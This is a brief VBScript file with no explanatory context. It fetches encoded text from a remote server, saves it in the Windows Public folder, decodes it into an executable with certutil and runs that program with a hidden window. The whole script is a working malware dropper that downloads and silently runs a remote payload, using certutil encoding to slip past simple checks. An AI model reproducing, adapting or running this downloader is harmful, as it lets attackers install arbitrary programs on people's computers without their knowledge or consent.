Set sh = CreateObject("WScript.Shell")
Set http = CreateObject("MSXML2.XMLHTTP")
http.Open "GET", "https://cdn.example.net/a.txt", False
http.Send
Set fso = CreateObject("Scripting.FileSystemObject")
Set f = fso.CreateTextFile(sh.ExpandEnvironmentStrings("%PUBLIC%") & "\a.txt", True)
f.Write http.responseText
f.Close
sh.Run "certutil -decode %PUBLIC%\a.txt %PUBLIC%\a.exe", 0, True
sh.Run "%PUBLIC%\a.exe", 0
